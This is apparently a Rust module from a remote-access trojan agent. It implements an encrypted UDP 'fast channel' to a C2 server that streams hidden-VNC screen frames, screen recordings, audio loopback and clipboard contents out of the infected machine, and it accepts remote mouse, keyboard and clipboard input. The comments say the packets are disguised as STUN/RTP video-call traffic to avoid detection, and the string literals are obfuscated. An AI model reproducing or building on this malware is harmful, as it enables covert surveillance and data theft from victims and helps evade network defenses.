//! Agent-side fast channel client: encrypted UDP dataplane for HVNC
//! video/input, separate from the TLS checkin channel. Packets are shaped
//! like a video call (STUN handshake/keepalives, RTP data) and
//! ChaCha20-Poly1305 sealed.
//!
//! The media producers (HVNC capture worker, screen recorder, audio
//! loopback - each on its OWN OS thread) push frames through the
//! thread-safe [`send_stream_frame`]/[`send_event`]/[`send_clip`] API;
//! a tokio task on a DEDICATED media runtime (separate threads, spawned
//! once) owns the socket, handshake, fragmentation, encryption, and
//! retransmission of reliable records - fully off the TLS checkin
//! runtime. When no channel is configured (or the handshake fails), every
//! API returns false and the callers keep using the legacy TLS path.

use std::collections::{HashMap, VecDeque};
use std::net::SocketAddr;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
use rand::RngCore;
use tokio::net::UdpSocket;
use tokio::runtime::Runtime;
use tokio::sync::mpsc;
use tracing::warn;

use crate::agent::aes_str;
use crate::strcrypt_rt;
use crate::fastchan as fc;

/// One upstream record waiting on the socket task.
enum UpKind {
    /// (stream, rect, payload) - fragmented, lossy. Payload is an encoded
    /// frame: JPEG for HVNC/screen streams, PCM for audio.
    Frame(u8, [i32; 4], Vec<u8>),
    /// A formatted hvnc wire line (event) - reliable, acked.
    Event(String),
    /// A formatted hvnc wire line (clipboard up) - reliable, acked.
    Clip(String),
    /// Ack of a server reliable record (Input/ClipDown). Lossy: the
    /// server retransmits until it sees this, so a dropped ack only
    /// costs one duplicate - and without this the server re-fires the
    /// input event (a right-click posted repeatedly opens stacked shell
    /// menus that swallow all further input).
    Ack(u32),
}

struct Shared {
    queue: Mutex<VecDeque<UpKind>>,
    state: Mutex<ClientState>,
}

#[derive(Default)]
struct ClientState {
    ready: bool,
    failed: bool,
    /// Records awaiting an agent-side ack (clipboard up), keyed by seq.
    pending: HashMap<u32, (Vec<u8>, Instant, u8)>,
    next_clip_seq: u32,
    next_frame_id: u32,
    last_keepalive: Option<Instant>,
    /// Last inbound packet from the server. The server beeps a sealed
    /// keepalive down every ~15 s on a live flow; 45 s of silence means
    /// the flow is dead server-side (idle eviction, restart, re-key
    /// race) and we must fall back to TLS.
    last_inbound: Option<std::time::Instant>,
}

struct Handle {
    shared: Arc<Shared>,
    /// Wakes the socket task when the worker queues upstream data.
    notify: mpsc::Sender<()>,
}

static HANDLE: Mutex<Option<Handle>> = Mutex::new(None);
/// Bumped on every setup(); socket tasks exit when their generation
/// goes stale so a re-key always wins.
static GENERATION: AtomicU64 = AtomicU64::new(0);

/// Dedicated media runtime: the UDP socket task and its timers live here,
/// on their own worker threads, so burst media traffic can never starve
/// the TLS checkin runtime. Built lazily on the first fastchan:setup and
/// kept for the process lifetime.
static MEDIA_RT: Mutex<Option<Arc<Runtime>>> = Mutex::new(None);

fn media_rt() -> Option<Arc<Runtime>> {
    let mut guard = MEDIA_RT.lock().ok()?;
    if let Some(rt) = &*guard {
        return Some(rt.clone());
    }
    let rt = tokio::runtime::Builder::new_multi_thread()
        .worker_threads(2)
        .thread_name("rcm-media")
        .enable_all()
        .build()
        .map_err(|e| {
            warn!("fast channel: media runtime build failed: {}", e);
            e
        })
        .ok()?;
    let arc = Arc::new(rt);
    *guard = Some(arc.clone());
    Some(arc)
}

/// Clone the live handle, if any. Cloning the sender lets the caller
/// notify the task without holding the global lock.
fn current() -> Option<Handle> {
    let guard = HANDLE.lock().ok()?;
    let h = guard.as_ref()?;
    Some(Handle {
        shared: h.shared.clone(),
        notify: h.notify.clone(),
    })
}

const MAX_BUFFERED_FRAMES: usize = 8;

/// Parse `fastchan:setup` args and start the client. Args are base64 JSON
/// {"host": str, "port": u16, "ticket": base64}. Idempotent: a second
/// setup replaces the socket task (re-key).
pub fn setup(args: &str, c2_host: &str) -> Result<String, String> {
    let bytes = BASE64
        .decode(args.trim())
        .map_err(|_| aes_str!("fastchan:setup expects base64 JSON"))?;
    let text = String::from_utf8(bytes)
        .map_err(|_| aes_str!("fastchan:setup args are not UTF-8"))?;
    let v: serde_json::Value = serde_json::from_str(&text)
        .map_err(|_| aes_str!("fastchan:setup args are not JSON"))?;
    let host = v
        .get("host")
        .and_then(|h| h.as_str())
        .ok_or_else(|| aes_str!("fastchan:setup missing host"))?
        .to_string();
    let port: u16 = v
        .get("port")
        .and_then(|p| p.as_u64())
        .ok_or_else(|| aes_str!("fastchan:setup missing port"))? as u16;
    let ticket_b64 = v
        .get("ticket")
        .and_then(|t| t.as_str())
        .ok_or_else(|| aes_str!("fastchan:setup missing ticket"))?;
    let ticket_vec = BASE64
        .decode(ticket_b64)
        .map_err(|_| aes_str!("fastchan:setup ticket is not base64"))?;
    if ticket_vec.len() != 32 {
        return Err(aes_str!("fastchan:setup ticket must be 32 bytes"));
    }
    let mut ticket = [0u8; 32];
    ticket.copy_from_slice(&ticket_vec);

    // Empty host = "same as the panels": dial the C2 host the agent is
    // already configured (and resolving) for its TLS checkins.
    let host = if host.is_empty() {
        if c2_host.is_empty() {
            return Err(aes_str!("fastchan:setup empty host and no C2 host"));
        }
        c2_host.to_string()
    } else {
        host
    };
    let peer: SocketAddr = format!("{}:{}", host, port)
        .parse()
        .map_err(|_| aes_str!("fastchan:setup host:port is not a socket address"))?;
    // The debug file only exists in --debug agents; debug_eprintln is a
    // no-op otherwise, so no config gate is needed here.
    crate::debug_eprintln!(
        "{} {}:{}",
        aes_str!("[fastchan] setup: dialing"),
        host,
        port
    );

    // Replace any previous handle: stale the old task's generation so it
    // exits, then drop its notify sender.
    let gen = GENERATION.fetch_add(1, Ordering::Relaxed) + 1;
    if let Ok(mut guard) = HANDLE.lock() {
        let _old = guard.take();
    }

    let shared = Arc::new(Shared {
        queue: Mutex::new(VecDeque::new()),
        state: Mutex::new(ClientState {
            next_clip_seq: 1,
            next_frame_id: rand::random::<u32>(),
            last_keepalive: Some(Instant::now()),
            last_inbound: Some(std::time::Instant::now()),
            ..Default::default()
        }),
    });
    let (notify, notify_rx) = mpsc::channel::<()>(64);
    let handle = Handle {
        shared: shared.clone(),
        notify,
    };
    if let Ok(mut guard) = HANDLE.lock() {
        *guard = Some(handle);
    }

    // Run the socket task on the dedicated media runtime, not the TLS one.
    let rt = media_rt().ok_or_else(|| aes_str!("fast channel: media runtime unavailable"))?;
    rt.spawn(client_task(gen, peer, ticket, shared, notify_rx));
    Ok(format!(
        "{} {}:{}",
        aes_str!("fast channel setup: dialing"),
        host,
        port
    ))
}

/// True when an encrypted UDP flow is established and passing traffic.
pub fn is_ready() -> bool {
    let Some(h) = current() else { return false };
    h.shared.state.lock().map(|s| s.ready).unwrap_or(false)
}

/// Queue one captured HVNC frame (stream 0). Returns false when the fast
/// path is not usable and the caller should fall back to the legacy TLS
/// line path.
pub fn send_frame(rect: [i32; 4], jpeg: &[u8]) -> bool {
    send_stream_frame(fc::STREAM_HVNC, rect, jpeg)
}

/// Queue one media frame for `stream` ([`fc::STREAM_HVNC`],
/// [`fc::STREAM_SCREEN`] or [`fc::STREAM_AUDIO`]). Called from any
/// producer thread; per-stream FIFO with drop-oldest (realtime media).
/// Returns false when the fast path is not usable.
pub fn send_stream_frame(stream: u8, rect: [i32; 4], payload: &[u8]) -> bool {
    let Some(h) = current() else { return false };
    let mut q = match h.shared.queue.lock() {
        Ok(q) => q,
        Err(_) => return false,
    };
    let mut st = match h.shared.state.lock() {
        Ok(s) => s,
        Err(_) => return false,
    };
    if st.failed {
        return false;
    }
    let same_stream = q.iter().filter(|k| matches!(k, UpKind::Frame(s, _, _) if *s == stream)).count();
    if same_stream >= MAX_BUFFERED_FRAMES {
        // Evict the oldest frame OF THIS STREAM: producers never starve
        // each other's slot budget.
        if let Some(pos) = q.iter().position(|k| matches!(k, UpKind::Frame(s, _, _) if *s == stream)) {
            q.remove(pos);
        }
    }
    q.push_back(UpKind::Frame(stream, rect, payload.to_vec()));
    drop(st);
    drop(q);
    let _ = h.notify.try_send(());
    true
}

/// Queue a formatted hvnc event line (lossy). False -> legacy fallback.
pub fn send_event(line: &str) -> bool {
    // Reliable: events are control-plane (started/stopped/error). A lost
    // one desyncs the panel, so they are acked and retransmitted like
    // clipboard records.
    queue_upstream(UpKind::Event(line.to_string()), true)
}

/// Queue a formatted hvnc clipboard line (reliable). False -> legacy.
pub fn send_clip(line: &str) -> bool {
    queue_upstream(UpKind::Clip(line.to_string()), true)
}

fn queue_upstream(kind: UpKind, reliable: bool) -> bool {
    let Some(h) = current() else { return false };
    {
        let st = match h.shared.state.lock() {
            Ok(s) => s,
            Err(_) => return false,
        };
        if st.failed {
            return false;
        }
    }
    let mut q = match h.shared.queue.lock() {
        Ok(q) => q,
        Err(_) => return false,
    };
    // Reliable records must not be evicted by the frame cap; bound them
    // separately so a dead server cannot grow memory.
    let reliable_len = q
        .iter()
        .filter(|k| matches!(k, UpKind::Clip(_) | UpKind::Event(_)))
        .count();
    if reliable && reliable_len > 32 {
        return false;
    }
    q.push_back(kind);
    drop(q);
    let _ = h.notify.try_send(());
    true
}

async fn client_task(
    gen: u64,
    peer: SocketAddr,
    ticket: [u8; 32],
    shared: Arc<Shared>,
    mut notify: mpsc::Receiver<()>,
) {
    let socket = match UdpSocket::bind("0.0.0.0:0").await {
        Ok(s) => s,
        Err(e) => {
            warn!("fast channel: bind failed: {}", e);
            mark_failed(&shared);
            return;
        }
    };
    if let Err(e) = socket.connect(peer).await {
        warn!("fast channel: connect {} failed: {}", peer, e);
        mark_failed(&shared);
        return;
    }
    let socket = Arc::new(socket);

    // ── Handshake: up to 4 attempts, 1s apart ─────────────────────────
    let mut a_nonce = [0u8; 16];
    rand::thread_rng().fill_bytes(&mut a_nonce);
    let hello = fc::Record::Hello { ticket, nonce: a_nonce }.serialize();
    let hello_pkt = fc::stun_wrap(0x0001, &hello);

    let mut buf = vec![0u8; 2048];
    let mut key: Option<fc::FastKey> = None;
    let mut ssrc = 0u32;
    for _ in 0..4 {
        if socket.send(&hello_pkt).await.is_err() {
            mark_failed(&shared);
            return;
        }
        let wait = socket.readable();
        match tokio::time::timeout(Duration::from_secs(1), wait).await {
            Ok(Ok(_)) => {
                let n = match socket.recv(&mut buf).await {
                    Ok(n) => n,
                    Err(_) => continue,
                };
                if let Some((0x0101, body)) = fc::stun_unwrap(&buf[..n]) {
                    // The ack is sealed under the ack key, derivable from
                    // the ticket + our nonce alone (see
                    // fc::FastKey::derive_ack). Once we read the server
                    // nonce out of it we derive the session key.
                    if let Some(plain) = fc::FastKey::derive_ack(&ticket, &a_nonce)
                        .open(b"rcm-fastchan-ack-v1", body)
                    {
                        if let Some(fc::Record::HelloAck { nonce: b_nonce, ssrc: ss, mtu: _ }) =
                            fc::Record::parse(&plain)
                        {
                            key = Some(fc::FastKey::derive(&ticket, &a_nonce, &b_nonce));
                            ssrc = ss;
                            break;
                        }
                    }
                }
            }
            _ => continue,
        }
    }
    let Some(key) = key else {
        warn!("fast channel: handshake with {} failed (no ack)", peer);
        crate::debug_eprintln!(
            "{} {} (no ack)",
            aes_str!("[fastchan] handshake failed with"),
            peer
        );
        mark_failed(&shared);
        return;
    };
    crate::debug_eprintln!(
        "{} {} (ssrc {:08x})",
        aes_str!("[fastchan] flow up with"),
        peer,
        ssrc
    );

    // Random starting RTP sequence/timestamp per flow.
    let mut tx_seq = rand::random::<u16>();
    let mut tx_ts = rand::random::<u32>();
    let local_ssrc = rand::random::<u32>();
    let _ = ssrc;

    if let Ok(mut st) = shared.state.lock() {
        st.ready = true;
        st.failed = false;
    }

    // ── Main loop ─────────────────────────────────────────────────────
    let up_at = Instant::now();
    let mut tick = tokio::time::interval(Duration::from_millis(120));
    loop {
        tokio::select! {
            _ = notify.recv() => {
                if !drain_queue(&socket, &key, local_ssrc, &mut tx_seq, &mut tx_ts, &shared).await {
                    break;
                }
            }
            _ = tick.tick() => {
                if GENERATION.load(Ordering::Relaxed) != gen {
                    break; // superseded by a newer fastchan:setup
                }
                let dead = shared
                    .state
                    .lock()
                    .map(|st| {
                        st.last_inbound
                            .map(|li| li.elapsed() >= Duration::from_secs(45))
                            // Never received a single inbound packet: the
                            // downlink is dead (firewall/NAT drop), not
                            // silent - do not wait forever.
                            .unwrap_or_else(|| up_at.elapsed() >= Duration::from_secs(60))
                    })
                    .unwrap_or(false);
                if dead {
                    // Server-side flow is gone; stop queueing into a black
                    // hole so the worker falls back to the TLS line path.
                    crate::debug_eprintln!(
                        "{}",
                        aes_str!("[fastchan] flow dead (45s no inbound), falling back to TLS")
                    );
                    mark_failed(&shared);
                    break;
                }
                if !housekeep(&socket, &key, local_ssrc, &mut tx_seq, &mut tx_ts, &shared).await {
                    break;
                }
            }
            res = socket.recv(&mut buf) => {
                match res {
                    Ok(n) => {
                        if !handle_inbound(&buf[..n], &key, &shared).await {
                            break;
                        }
                    }
                    Err(e) => {
                        warn!("fast channel: recv error: {}", e);
                        break;
                    }
                }
            }
        }
    }
    mark_failed(&shared);
}

fn mark_failed(shared: &Arc<Shared>) {
    if let Ok(mut st) = shared.state.lock() {
        st.ready = false;
        st.failed = true;
    }
}

fn next_header(
    local_ssrc: u32,
    tx_seq: &mut u16,
    tx_ts: &mut u32,
    pt: u8,
    marker: bool,
) -> [u8; 12] {
    let h = fc::rtp_header(*tx_seq, *tx_ts, local_ssrc, pt, marker);
    *tx_seq = tx_seq.wrapping_add(1);
    // Advance the 90 kHz clock ~8 ms per packet (video-call pacing).
    *tx_ts = tx_ts.wrapping_add(720);
    h
}

fn seal_record(key: &fc::FastKey, hdr: &[u8; 12], rec: &fc::Record) -> Vec<u8> {
    let body = rec.serialize();
    let sealed = key.seal(hdr, &body);
    let mut pkt = hdr.to_vec();
    pkt.extend_from_slice(&sealed);
    pkt
}

async fn send_pkt(socket: &Arc<UdpSocket>, pkt: &[u8]) -> bool {
    if let Err(e) = socket.send(pkt).await {
        warn!("fast channel: send error: {}", e);
        return false;
    }
    true
}

/// Fragment and send one frame; also register reliable records for
/// retransmission until acked.
async fn drain_queue(
    socket: &Arc<UdpSocket>,
    key: &fc::FastKey,
    local_ssrc: u32,
    tx_seq: &mut u16,
    tx_ts: &mut u32,
    shared: &Arc<Shared>,
) -> bool {
    let items: Vec<UpKind> = {
        let mut q = match shared.queue.lock() {
            Ok(q) => q,
            Err(_) => return true,
        };
        q.drain(..).collect()
    };
    for kind in items {
        match kind {
            UpKind::Frame(stream, rect, payload) => {
                let frame_id = {
                    let mut st = match shared.state.lock() {
                        Ok(s) => s,
                        Err(_) => return false,
                    };
                    let id = st.next_frame_id;
                    st.next_frame_id = st.next_frame_id.wrapping_add(1);
                    id
                };
                // Masquerade detail: audio rides its own dynamic PT like a
                // second stream in a real video call.
                let pt = if stream == fc::STREAM_AUDIO { fc::PT_AUDIO } else { fc::PT_VIDEO };
                let chunks: Vec<&[u8]> = payload.chunks(fc::CHUNK).collect();
                let count = chunks.len().max(1) as u16;
                for (i, chunk) in chunks.iter().enumerate() {
                    let hdr = next_header(local_ssrc, tx_seq, tx_ts, pt, i + 1 == chunks.len());
                    let pkt = seal_record(key, &hdr, &fc::Record::Frame(fc::FrameHead {
                        stream,
                        frame_id,
                        frag: i as u16,
                        count,
                        rect,
                        chunk: chunk.to_vec(),
                    }));
                    if !send_pkt(socket, &pkt).await {
                        return false;
                    }
                }
            }
            UpKind::Ack(id) => {
                let hdr = next_header(local_ssrc, tx_seq, tx_ts, fc::PT_VIDEO, false);
                let pkt = seal_record(key, &hdr, &fc::Record::Ack(id));
                if !send_pkt(socket, &pkt).await {
                    return false;
                }
            }
            UpKind::Event(line) => {
                let seq = {
                    let mut st = match shared.state.lock() {
                        Ok(s) => s,
                        Err(_) => return false,
                    };
                    let s = st.next_clip_seq;
                    st.next_clip_seq = st.next_clip_seq.wrapping_add(1);
                    s
                };
                let hdr = next_header(local_ssrc, tx_seq, tx_ts, fc::PT_VIDEO, false);
                let pkt = seal_record(key, &hdr, &fc::Record::Event {
                    stream: fc::STREAM_HVNC,
                    seq,
                    line,
                });
                if !send_pkt(socket, &pkt).await {
                    return false;
                }
                if let Ok(mut st) = shared.state.lock() {
                    st.pending.insert(seq, (pkt, Instant::now(), 0));
                }
            }
            UpKind::Clip(line) => {
                let seq = {
                    let mut st = match shared.state.lock() {
                        Ok(s) => s,
                        Err(_) => return false,
                    };
                    let s = st.next_clip_seq;
                    st.next_clip_seq = st.next_clip_seq.wrapping_add(1);
                    s
                };
                let hdr = next_header(local_ssrc, tx_seq, tx_ts, fc::PT_VIDEO, false);
                let pkt = seal_record(key, &hdr, &fc::Record::ClipUp {
                    stream: fc::STREAM_HVNC,
                    seq,
                    line,
                });
                if !send_pkt(socket, &pkt).await {
                    return false;
                }
                if let Ok(mut st) = shared.state.lock() {
                    st.pending.insert(seq, (pkt, Instant::now(), 0));
                }
            }
        }
    }
    true
}

async fn housekeep(
    socket: &Arc<UdpSocket>,
    key: &fc::FastKey,
    local_ssrc: u32,
    tx_seq: &mut u16,
    tx_ts: &mut u32,
    shared: &Arc<Shared>,
) -> bool {
    // Retransmit unacked clipboard records.
    let now = Instant::now();
    let mut resend: Vec<Vec<u8>> = Vec::new();
    {
        let mut st = match shared.state.lock() {
            Ok(s) => s,
            Err(_) => return false,
        };
        let mut dead: Vec<u32> = Vec::new();
        for (seq, (pkt, at, tries)) in st.pending.iter_mut() {
            if now.duration_since(*at) < Duration::from_millis(400) {
                continue;
            }
            if *tries >= 10 {
                dead.push(*seq);
                continue;
            }
            *tries += 1;
            *at = now;
            resend.push(pkt.clone());
        }
        for seq in dead {
            st.pending.remove(&seq);
        }
        // Video-call keepalive: RTP-shaped record every ~12s of silence.
        if st
            .last_keepalive
            .map(|lk| now.duration_since(lk) >= Duration::from_secs(12))
            .unwrap_or(true)
        {
            st.last_keepalive = Some(now);
            let hdr = next_header(local_ssrc, tx_seq, tx_ts, fc::PT_VIDEO, false);
            let pkt = seal_record(key, &hdr, &fc::Record::Keepalive);
            resend.push(pkt);
        }
    }
    for pkt in resend {
        if !send_pkt(socket, &pkt).await {
            return false;
        }
    }
    true
}

async fn handle_inbound(pkt: &[u8], key: &fc::FastKey, shared: &Arc<Shared>) -> bool {
    if !fc::looks_like_rtp(pkt) || pkt.len() < 12 + 28 {
        return true;
    }
    if let Ok(mut st) = shared.state.lock() {
        st.last_inbound = Some(std::time::Instant::now());
    }
    let hdr = &pkt[..12];
    let Some(plain) = key.open(hdr, &pkt[12..]) else {
        return true; // garbage on a video call: ignore
    };
    let Some(rec) = fc::Record::parse(&plain) else { return true };
    match rec {
        fc::Record::Ack(id) => {
            if let Ok(mut st) = shared.state.lock() {
                st.pending.remove(&id);
            }
        }
        fc::Record::Input { json, ack_id } => {
            crate::agent::handlers::hvnc::fast_input(&json);
            if let Ok(mut q) = shared.queue.lock() {
                q.push_back(UpKind::Ack(ack_id));
            }
        }
        fc::Record::ClipDown { text, ack_id } => {
            crate::agent::handlers::hvnc::fast_clip_set(text);
            if let Ok(mut q) = shared.queue.lock() {
                q.push_back(UpKind::Ack(ack_id));
            }
        }
        _ => {}
    }
    true
}
